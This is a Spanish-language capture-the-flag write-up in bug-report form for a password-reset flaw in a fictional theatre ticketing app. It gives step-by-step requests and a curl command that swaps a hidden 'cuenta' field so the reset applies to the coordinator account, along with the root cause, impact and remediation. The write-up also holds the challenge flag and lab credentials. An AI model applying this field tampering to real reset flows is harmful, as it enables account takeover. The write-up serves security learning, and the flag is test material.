# Recuperación para la cuenta equivocada: Tramoya Cultura

**Flag:** VDP{lote5_w07_2it707ix3kt8w8}

**Resumen**

El flujo de recuperación de contraseña de Tramoya Cultura envía un enlace `/recuperar/{token}` que dice servir «solo para la cuenta que lo pidió», pero el formulario del enlace incluye un campo oculto `cuenta` con el usuario y el servidor cambia la contraseña de la cuenta indicada en ese campo, no la que está ligada al token. Un usuario de público (`espectador`) puede pedir un enlace para su propia cuenta, leerlo en su buzón de pruebas y, al enviar el `POST /recuperar/{token}`, cambiar el campo oculto `cuenta` a `coordinacion` (la cuenta de coordinación de salas y taquilla). El servidor responde «La cuenta coordinacion ya tiene contraseña nueva»; iniciando sesión como `coordinacion` y abriendo `/taquilla/constancia` se accede a la constancia privada `CT-2026-1219-RUA`, que contiene el código de verificación `VDP{lote5_w07_2it707ix3kt8w8}`.

**Pasos para reproducir**

1. Iniciar sesión como `espectador` / `Butaca-platea-2026` (`POST /ingresar`). La cuenta de público tiene su buzón de pruebas en `/buzon`.

2. Pedir un enlace de recuperación para la propia cuenta: `GET /recuperar` muestra el formulario `POST /recuperar` con `_csrf` y `usuario`; enviar `usuario=espectador`. El servidor responde `302` a `/recuperar?enviado=1`.

3. Leer el buzón `GET /buzon`: aparece el mensaje «Recupera el acceso a tu cuenta» con el enlace `https://b39ec5fb0c90.vpd.do/recuperar/VVmjgzOgV95Fd5C4MNZI5_LPdAHqWNRJ94iIkgnSKJI` (vence en 15 minutos y sirve una sola vez).

4. Abrir `GET /recuperar/VVmjgzOgV95Fd5C4MNZI5_LPdAHqWNRJ94iIkgnSKJI`. El HTML del formulario contiene:

   ```html
   <form class="form" method="post">
     <input type="hidden" name="_csrf" value="…">
     <input type="hidden" name="cuenta" value="espectador">
     <input id="nueva" name="nueva" type="password" ...>
     <input id="confirmar" name="confirmar" type="password" ...>
     ...
   </form>
   ```

   Aunque la página dice «Cuenta espectador · Espectador de pruebas» y la ayuda afirma que el enlace sirve «una sola vez y solo para la cuenta que lo pidió», el campo `cuenta` viaja en el formulario y el servidor confía en él.

5. Enviar el `POST /recuperar/VVmjgzOgV95Fd5C4MNZI5_LPdAHqWNRJ94iIkgnSKJI` cambiando `cuenta` a `coordinacion` y fijando una contraseña nueva válida (ejemplo: `NuevaClave2027x`) en `nueva` y `confirmar`, con el `_csrf` de la sesión:

   ```
   curl -sS -i -b 'tramoya_sesion=<sesión-de-espectador>' \
     -X POST 'https://<copia>.vpd.do/recuperar/VVmjgzOgV95Fd5C4MNZI5_LPdAHqWNRJ94iIkgnSKJI' \
     --data-urlencode '_csrf=<token-csrf>' \
     --data-urlencode 'cuenta=coordinacion' \
     --data-urlencode 'nueva=NuevaClave2027x' \
     --data-urlencode 'confirmar=NuevaClave2027x'
   ```

   Respuesta `HTTP/2 200` con el mensaje: «Listo. Contraseña actualizada. La cuenta coordinacion ya tiene contraseña nueva. Cerramos las sesiones que tenía abiertas y este enlace ya no sirve.»

6. Iniciar sesión con la cuenta tomada `coordinacion` usando la contraseña nueva: `POST /ingresar` con `usuario=coordinacion` y `clave=NuevaClave2027x` devuelve `302` con `location: /taquilla` (la cuenta de coordinación, que antes respondía `403` en `/taquilla` desde la cuenta de público).

7. Abrir `GET /taquilla/constancia`: se muestra «Constancia de cierre de taquilla N.º CT-2026-1219-RUA» (función «Los relojes de doña Inés · preestreno», Sala Ruana, 70 boletas, recaudo total $1.282.000, arqueo de caja sin diferencias). Al final aparece «Código de verificación de la constancia»: `VDP{lote5_w07_2it707ix3kt8w8}`. También `GET /taquilla` muestra las 14 funciones programadas, 672 boletas por vender y los 4 cierres de diciembre.

**Causa raíz**

El token de recuperación se valida (existe, vigente y de un solo uso), pero al procesar la nueva contraseña el servidor resuelve la cuenta objetivo a partir del campo `cuenta` que envía el cliente en el formulario, en lugar de obtenerla del registro del token en el servidor. El enlace emitido para `espectador` es válido para cambiar la contraseña de cualquier otro usuario si se manipula ese campo oculto (por ejemplo `coordinacion`). Es un bypass de autorización por clave controlada por el usuario (CWE-639 / CWE-640: password reset token no ligado a la cuenta) que permite tomar cualquier cuenta del sistema.

**Impacto**

Cualquier cuenta de público puede tomar el control de cuentas ajenas, incluida la de coordinación de salas y taquilla (`coordinacion`), sin conocer sus contraseñas. Con `coordinacion` se accede a `/taquilla` y a las constancias privadas de cierre con el arqueo de caja y los recaudos de cada función (información financiera privada), y a cualquier otra función reservada a esa cuenta. El fallo rompe el aislamiento de cuentas y la promesa de la ayuda de que el enlace sirve «solo para la cuenta que lo pidió».

**Remediación sugerida**

1. En el `POST /recuperar/{token}`, obtener la cuenta objetivo exclusivamente del registro almacenado para el token (token → id de cuenta, guardado en el servidor) y no leer un campo `cuenta` del cuerpo. Si se mantiene en el HTML por compatibilidad, ignorarlo o rechazar el `POST` si `cuenta != cuenta_del_token` (con `403`/`422`).
2. No confiar en ningún identificador de usuario que venga en el formulario para operar la contraseña; usar la cuenta ligada al token y consumir el token de forma atómica (marca de un solo uso) dentro de la misma transacción que actualiza la contraseña.
3. Mantener las propiedades ya anunciadas: token aleatorio con suficiente entropía, almacenado como hash, caducidad de 15 minutos, invalidación al emitir otro o al cambiar la contraseña, y cierre de sesiones abiertas tras el cambio (verificado en este caso).
4. Añadir pruebas de regresión: (a) pedir enlace para `espectador` y enviar `POST` con `cuenta=coordinacion` → debe rechazarse y la contraseña de `coordinacion` no debe cambiar; (b) el `POST` con la cuenta correcta cambia solo la de `espectador`; (c) token usado una segunda vez → rechazo; (d) token vencido → rechazo; (e) cualquier intento de cambiar la contraseña de otra cuenta por manipulación de campos → `403`/`422`.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 32, «Recuperación para la cuenta equivocada: Tramoya Cultura».
- Aplicación: `/ayuda` (olvidé mi contraseña; buzón de pruebas; cuenta `coordinacion` y constancias privadas), `/recuperar`, `/buzon`, `/cuenta`, `/taquilla` y `/taquilla/constancia`.
- Evidencia: enlace `GET /recuperar/VVmjgzOgV95Fd5C4MNZI5_LPdAHqWNRJ94iIkgnSKJI`, formulario con `<input name="cuenta" value="espectador">`, `POST /recuperar/{token}` con `cuenta=coordinacion`, inicio de sesión como `coordinacion` y constancia `CT-2026-1219-RUA` con el código `VDP{lote5_w07_2it707ix3kt8w8}`.
